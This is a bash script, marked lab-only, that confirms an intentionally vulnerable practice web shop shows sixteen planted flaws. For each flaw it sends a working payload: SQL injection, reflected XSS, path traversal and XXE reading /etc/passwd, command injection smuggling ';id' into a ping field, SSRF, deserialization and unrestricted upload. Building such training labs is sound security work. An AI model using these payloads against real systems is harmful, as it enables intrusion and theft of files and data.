#!/bin/bash
# VulnShop Verification Script (Lab Only)

BASE="${1:-http://localhost:8000}"
GREEN="\033[0;32m"
RED="\033[0;31m"
NC="\033[0m"

check() {
    local name="$1"
    local status="$2"
    if [ "$status" = "PASS" ]; then
        echo -e "[${GREEN}PASS${NC}] $name"
    else
        echo -e "[${RED}FAIL${NC}] $name"
    fi
}

echo "=== VulnShop Vulnerability Verification ($BASE) ==="

# 1. Homepage & Banner
RESP=$(curl -s "$BASE/")
echo "$RESP" | grep -q "INTENTIONALLY VULNERABLE" && check "Banner & Homepage" "PASS" || check "Banner & Homepage" "FAIL"

# 2. SQL Injection - Search
RESP=$(curl -s -G "$BASE/search" --data-urlencode "q=' OR '1'='1")
echo "$RESP" | grep -q "Wireless Bluetooth Headphones" && check "A03 SQLi Search" "PASS" || check "A03 SQLi Search" "FAIL"

# 3. Reflected XSS
RESP=$(curl -s -G "$BASE/greet" --data-urlencode "name=<script>alert(1)</script>")
echo "$RESP" | grep -q "<script>alert(1)</script>" && check "A03 Reflected XSS" "PASS" || check "A03 Reflected XSS" "FAIL"

# 4. IDOR - Profile
RESP=$(curl -s "$BASE/profile/1")
echo "$RESP" | grep -q "admin@vulnshop.test" && check "A01 IDOR Profile" "PASS" || check "A01 IDOR Profile" "FAIL"

# 5. IDOR - Orders
RESP=$(curl -s "$BASE/orders/1")
echo "$RESP" | grep -q "Order #1" && check "A01 IDOR Orders" "PASS" || check "A01 IDOR Orders" "FAIL"

# 6. Admin Panel without Auth
CODE=$(curl -s -o /dev/null -w "%{http_code}" "$BASE/admin/users")
[ "$CODE" = "200" ] && check "A01 Admin No Auth" "PASS" || check "A01 Admin No Auth" "FAIL"

# 7. LFI
RESP=$(curl -s "$BASE/pages?file=../../../../etc/passwd")
echo "$RESP" | grep -q "root:" && check "A01/A03 LFI (/etc/passwd)" "PASS" || check "A01/A03 LFI (/etc/passwd)" "FAIL"

# 8. .env Leak (/debug)
RESP=$(curl -s "$BASE/debug")
echo "$RESP" | grep -q "SECRET_API_KEY" && check "A02 .env Leak (/debug)" "PASS" || check "A02 .env Leak (/debug)" "FAIL"

# 9. phpinfo()
RESP=$(curl -s "$BASE/phpinfo")
echo "$RESP" | grep -q "PHP Version" && check "A05 phpinfo()" "PASS" || check "A05 phpinfo()" "FAIL"

# 10. Logs without Auth
CODE=$(curl -s -o /dev/null -w "%{http_code}" "$BASE/logs")
[ "$CODE" = "200" ] && check "A09 Logs No Auth" "PASS" || check "A09 Logs No Auth" "FAIL"

# 11. Command Injection
RESP=$(curl -s -X POST "$BASE/tools/ping" -d "host=127.0.0.1;id")
echo "$RESP" | grep -q "uid=" && check "A03 Command Injection" "PASS" || check "A03 Command Injection" "FAIL"

# 12. SSRF
RESP=$(curl -s -X POST "$BASE/tools/fetch" -d "url=http://127.0.0.1:8000/about")
echo "$RESP" | grep -q "guzzlehttp/guzzle" && check "A10 SSRF (/tools/fetch)" "PASS" || check "A10 SSRF (/tools/fetch)" "FAIL"

# 13. Insecure Deserialization (/api/prefs)
PAYLOAD=$(php -r 'echo base64_encode(serialize(["theme"=>"dark"]));' 2>/dev/null || echo "YToxOntzOjU6InRoZW1lIjtzOjQ6ImRhcmsiO30=")
RESP=$(curl -s -b "prefs=$PAYLOAD" "$BASE/api/prefs")
echo "$RESP" | grep -q "dark" && check "A08 Deserialization (/api/prefs)" "PASS" || check "A08 Deserialization (/api/prefs)" "FAIL"

# 14. XXE (/api/import)
RESP=$(curl -s -X POST "$BASE/api/import" -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root><data>&xxe;</data></root>')
echo "$RESP" | grep -q "root:" && check "XXE (/api/import)" "PASS" || check "XXE (/api/import)" "FAIL"

# 15. Open Redirect
CODE=$(curl -s -o /dev/null -w "%{http_code}" "$BASE/redirect?url=https://example.com")
[ "$CODE" = "302" ] && check "Open Redirect (/redirect)" "PASS" || check "Open Redirect (/redirect)" "FAIL"

# 16. Unrestricted File Upload
TMP_FILE=$(mktemp --suffix=.txt)
echo "vulnshop-upload-test" > "$TMP_FILE"
curl -s -F "file=@$TMP_FILE" "$BASE/upload" > /dev/null
BN=$(basename "$TMP_FILE")
RESP=$(curl -s "$BASE/uploads/$BN")
rm -f "$TMP_FILE"
echo "$RESP" | grep -q "vulnshop-upload-test" && check "Unrestricted Upload (/upload)" "PASS" || check "Unrestricted Upload (/upload)" "FAIL"

echo "=== Verification Complete ==="
